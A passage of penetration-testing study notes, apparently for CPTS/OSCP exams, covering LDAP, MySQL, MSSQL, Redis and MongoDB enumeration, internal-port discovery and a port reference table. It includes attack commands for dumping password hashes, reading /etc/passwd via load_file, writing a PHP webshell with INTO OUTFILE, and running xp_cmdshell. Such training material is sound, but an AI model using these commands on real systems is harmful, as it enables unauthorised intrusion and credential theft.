# ── ATTACKER MACHINE ──────────────────────────────────────────
ldapsearch -x -H ldap://<target> -s base namingcontexts       # find the base DN
ldapsearch -x -H ldap://<target> -b "DC=domain,DC=local"      # dump (if anonymous allowed)
```

Look for: users, groups, and **description** fields (passwords are sometimes left there). Full AD workflow → [[0.3 enumeration]].

---

## Databases

Try blank and default credentials first. A database often holds the next credential — or gives command execution.

### MySQL (3306)

MySQL is an open-source relational database, usually on **TCP 3306**. It's the "M" in the **LAMP** (Linux/Apache/MySQL/PHP) and **LEMP** (Nginx) stacks, so a web app on the same box almost always has a MySQL account and connection string sitting in a config file on disk. **MariaDB** is a drop-in fork — same client, same commands; the banner just says MariaDB. It shouldn't face the internet, but temporary/forgotten exposure is common.

What's worth pulling: application tables (customers, usernames, **password hashes**, emails, config), the `mysql.user` table (DB-account hashes), and — with enough privilege — local file read/write and even command execution.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 3306 --script "mysql*" <target>
```

Useful scripts (several run in `-sC` already):

|Script|What it does|
|---|---|
|`mysql-info`|Protocol, **exact version**, capabilities, auth-plugin, salt|
|`mysql-empty-password`|Checks root (and others) for a blank password|
|`mysql-enum`|Enumerates valid usernames|
|`mysql-users` / `mysql-databases`|Lists accounts / databases (needs creds)|
|`mysql-dump-hashes`|Dumps password hashes (needs creds)|
|`mysql-vuln-cve2012-2122`|Auth-bypass check (old MySQL/MariaDB)|

> **[FIELD NOTE] `mysql-empty-password` is a classic false positive.** HTB's scan reported `root account has empty password` and listed ten "valid" accounts — but the box actually used a fixed root password. **Always confirm by connecting.** An empty-password report means "try it", not "it's true".

#### Step 2 — Connect

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
mysql -u root -h <target>                 # blank password?
mysql -u root -pP4SSw0rd -h <target>      # NO space between -p and the password
mysql -u root -p -h <target>              # prompt for the password instead (keeps it out of history)
```

> **`-p` quirk:** the password is glued to the flag — `-pP4SSw0rd`, not `-p P4SSw0rd` (a space makes mysql read the next word as the database name). A bare `-p` prompts interactively.

Reading the errors:

|Message|Meaning|
|---|---|
|`ERROR 1045 (28000): Access denied … (using password: NO)`|Blank password rejected — you need a real one|
|`ERROR 1045 … (using password: YES)`|Wrong password|
|`ERROR 2002 / 2003 … Can't connect`|Not reachable / bound to localhost only (`bind-address` / `skip-networking`)|
|`Host '…' is not allowed to connect`|Your IP isn't in the account's allowed hosts|

#### Step 3 — Enumerate from the prompt

```sql
show databases;                                   -- what's here
select version();                                 -- exact version → searchsploit
select user(); select current_user();             -- who am I / from where
use <database>;  show tables;                      -- pick a DB, list its tables
show columns from <table>;                         -- column names
select * from <table>;                             -- dump it
select * from <table> where <col> = "<string>";    -- search

-- credentials to loot
select user,authentication_string from mysql.user; -- DB-account hashes (8.0/5.7; older: `password` col)
select host,unique_users from sys.host_summary;     -- which hosts/users connect
```

The databases that always exist: **`information_schema`** and **`sys`** (metadata / management), **`performance_schema`**, and **`mysql`** (accounts + grants — `mysql.user` is the hash target). The real prize is usually a **custom app database** (e.g. `wordpress`) holding user tables and config.

|Command|Description|
|---|---|
|`mysql -u <user> -p<pass> -h <IP>`|Connect (no space after `-p`)|
|`show databases;`|List databases|
|`use <database>;`|Select a database|
|`show tables;`|List tables in the selected database|
|`show columns from <table>;`|List a table's columns|
|`select * from <table>;`|Dump a table|
|`select * from <table> where <col> = "<str>";`|Search a table|

#### Step 4 — Privileged abuse (file read/write → RCE)

With a high-privilege account you can go past reading data:

```sql
-- what can this account do, and is file I/O allowed?
show grants;
show variables like 'secure_file_priv';    -- '' = read/write anywhere · NULL = disabled · /path = limited

-- read local files as the mysql OS user
select load_file('/etc/passwd');
select load_file('/var/www/html/config.php');    -- app DB creds, reused elsewhere

-- write a webshell IF secure_file_priv allows it AND you know the webroot
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/sh.php';
```

> **`secure_file_priv` is the gate.** Empty = `LOAD_FILE` / `INTO OUTFILE` work anywhere (read `/etc/passwd`, drop a webshell). A path = limited to that directory. `NULL` = disabled. (MSSQL's `xp_cmdshell`, below, is the direct-RCE equivalent.)

#### `mysqld.cnf` — dangerous settings (on a compromised host)

Config lives in `/etc/mysql/` (`mysqld.cnf` plus files under `conf.d/`). `grep -v "#" /etc/mysql/mysql.conf.d/mysqld.cnf | sed -r '/^\s*$/d'`.

|Setting|Why it matters to you|
|---|---|
|`user`|OS account MySQL runs as — if it's `root`, your file writes land as root|
|`password`|A password **in cleartext** in the config — read it via LFI or a shell and reuse it|
|`admin_address`|Admin-interface listen IP — also set in cleartext|
|`bind-address = 0.0.0.0`|Listening on all interfaces (vs `127.0.0.1` = localhost only)|
|`secure_file_priv`|Blank/unset → `LOAD_FILE` / `INTO OUTFILE` enabled (file read/write)|
|`debug` / `sql_warnings`|Verbose error output → leaks query structure and data (aids SQLi)|

> **Report it:** a cleartext password in a world-readable `mysqld.cnf`, `secure_file_priv` empty, or MySQL exposed to the network are all findings. Credentials found here get tried on **SSH and every other service** — reuse is the norm.

### MSSQL (1433)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -p 1433 --script ms-sql-info,ms-sql-ntlm-info <target>
mssqlclient.py <user>:'<pass>'@<target>                 # SQL login
mssqlclient.py <domain>/<user>:'<pass>'@<target> -windows-auth
#   SQL> enable_xp_cmdshell   then   xp_cmdshell whoami   ← command execution (needs sysadmin)
```

### Redis (6379) / MongoDB (27017)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
redis-cli -h <target>                     # info · keys * · get <key> · config get dir
mongosh mongodb://<target>:27017          # show dbs · use <db> · show collections · db.<col>.find()
#   (older Kali: `mongo` — deprecated, replaced by mongosh)
```

---

## Internal Services — Ports You Can Only See From Inside

Once you have a shell, list what's listening **locally**. Services bound to `127.0.0.1` never showed up in your Nmap scan, and admins often protect them weakly because "only localhost can reach it." (SNMP bound to `127.0.0.1` via `agentaddress` is a common one — reachable now that you're inside.)

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
ss -tulpn                  # or: netstat -tulpn   (Windows: netstat -ano | findstr LISTENING)
```

```
tcp  0.0.0.0:80       LISTEN   ← reachable from anywhere (already in your scan)
tcp  127.0.0.1:8888   LISTEN   ← localhost ONLY — investigate
```

`-t` TCP · `-u` UDP · `-l` listening · `-p` owning process (blank/`-` = you need root to see it) · `-n` numbers, no name lookups.

```bash
# ── TARGET MACHINE — what is it? ──────────────────────────────
nc 127.0.0.1 8888
curl -s http://127.0.0.1:8888/

# ── ATTACKER MACHINE — reach it from your box with an SSH tunnel ──
ssh -L 8888:127.0.0.1:8888 user@<target>     # then browse http://127.0.0.1:8888
```

No SSH? Chisel / Ligolo-ng → [[pivoting]]. (Meterpreter `portfwd` also works — ⚠️ OSCP Metasploit limit.)

---

## Quick Reference — Port → First Step

|Port|Service|First step|
|---|---|---|
|21|FTP|`nmap -sV -sC -p21` → `ftp` as anonymous → `wget -m` → test `put`|
|69/udp|TFTP|`nmap -sU -p69 --script tftp-enum` → `tftp` → `get <guessed file>`|
|22|SSH|banner; find creds/keys elsewhere|
|25/465/587|SMTP|`nmap -sC` → `nc` + `EHLO` → `smtp-user-enum` (VRFY/RCPT, test a fake name first) → `smtp-open-relay`|
|53|DNS|`dig ns/any … @<target>` → `dig axfr <domain> @<target>` (every zone) → `dnsenum` brute force|
|80/443/8080/8443|HTTP(S)|`curl -I`, `whatweb`, `gobuster dir`|
|110/995|POP3(S)|`nmap -sC` (cert → hostname/email) → `openssl s_client -connect <target>:995 -quiet` → `USER`/`PASS`/`RETR 1` · inbox only|
|111/2049|rpcbind / NFS|`nmap --script "nfs*"` → `showmount -e` → `mount` → `ls -n` → impersonate UID|
|135/139/445|SMB / RPC|`nxc smb` → `smbclient -N -L` → `rpcclient -U "" -N` → `enum4linux-ng -A`|
|143/993|IMAP(S)|`nmap -sC` → `openssl s_client -connect <target>:993 -quiet` → `a1 LOGIN u p` → `LIST` → `EXAMINE <folder>` → `FETCH 1 BODY.PEEK[]` · check **every** folder · `hydra -e nsr`|
|161/udp|SNMP|`onesixtyone` (find community) → `snmpwalk -v2c -c <str>` (esp. process-args `…25.4.2.1.5`) → `braa` · 161 open, no string works = likely v3|
|389/636|LDAP|`ldapsearch -x … namingcontexts`|
|1433|MSSQL|`mssqlclient.py` → `xp_cmdshell`|
|3306|MySQL|`nmap --script "mysql*"` (confirm empty-pw by hand) → `mysql -u root -p<pass> -h <target>` → `mysql.user` hashes · `secure_file_priv` → file R/W|
|3389|RDP|`nmap --script rdp-ntlm-info` → `xfreerdp`|
|5985/5986|WinRM|`nxc winrm` → `evil-winrm`|
|6379|Redis|`redis-cli -h <target>` → `keys *`|
|27017|MongoDB|`mongosh mongodb://<target>:27017`|

---

## Exam Tips (CPTS / OSCP)

- **`-p-` on every host, every time** — and save with `-oA`. Missing one port loses you the box, and the files are report evidence.
- **Scan with `sudo`** — otherwise you silently get the slower connect scan.
- **Host "down" but you know it's there?** `-Pn`. Many Windows hosts drop ping.
- **`filtered` isn't empty** — a fast ICMP reject means a firewall rule targets that port; come back to it, especially after pivoting.
- **UDP top-100 when stuck** — SNMP on 161 is the classic missed foothold; always walk the process-arguments OID (`1.3.6.1.2.1.25.4.2.1.5`) for leaked passwords.
- **Null/guest sessions first** on SMB and RPC; anonymous first on FTP and LDAP; `public`/`private` first on SNMP.
- **Build a username list before any brute force** — SMTP `VRFY`, `rpcclient enumdomusers`, `--rid-brute`, SNMP `sysContact` — and check the lockout policy first.
- **`searchsploit` every version `-sV` gives you** — then read the exploit before running it.
- **Every credential gets tried on every service** — SSH, SMB, WinRM, RDP, databases.
- **Scanning through a pivot?** Use `-sT -Pn` — SYN and ping scans don't work through a SOCKS proxy.
- **OSCP:** Metasploit (auxiliary scanners included) is one machine only; no mass scanners like Nessus/OpenVAS; no sqlmap — check the current exam guide.